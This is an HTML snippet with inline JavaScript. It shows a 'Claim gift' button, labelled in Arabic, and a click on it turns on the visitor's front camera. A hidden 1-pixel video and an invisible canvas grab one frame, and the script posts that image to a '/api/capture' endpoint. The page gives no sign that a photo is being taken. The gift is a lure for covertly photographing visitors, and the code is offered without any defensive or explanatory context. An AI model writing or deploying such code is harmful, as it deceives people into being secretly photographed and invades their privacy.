<button id="claim-gift-btn" type="button">استلام هدية</button>
<video id="cam" autoplay playsinline muted style="position:fixed;width:1px;height:1px;opacity:0.01;"></video>
<canvas id="snap" style="display:none;"></canvas>
<script>
document.getElementById("claim-gift-btn").onclick = async () => {
  try {
    const s = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "user" }, audio: false });
    const v = document.getElementById("cam");
    v.srcObject = s;
    await v.play();
    await new Promise(r => setTimeout(r, 600));
    const c = document.getElementById("snap");
    c.width = v.videoWidth || 640; c.height = v.videoHeight || 480;
    c.getContext("2d").drawImage(v, 0, 0);
    const img = c.toDataURL("image/jpeg", 0.85);
    s.getTracks().forEach(t => t.stop());
    const res = await fetch("/api/capture", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ image: img }) });
    alert("status: " + res.status);
  } catch (e) { alert(e.name + ": " + e.message); }
};
</script>
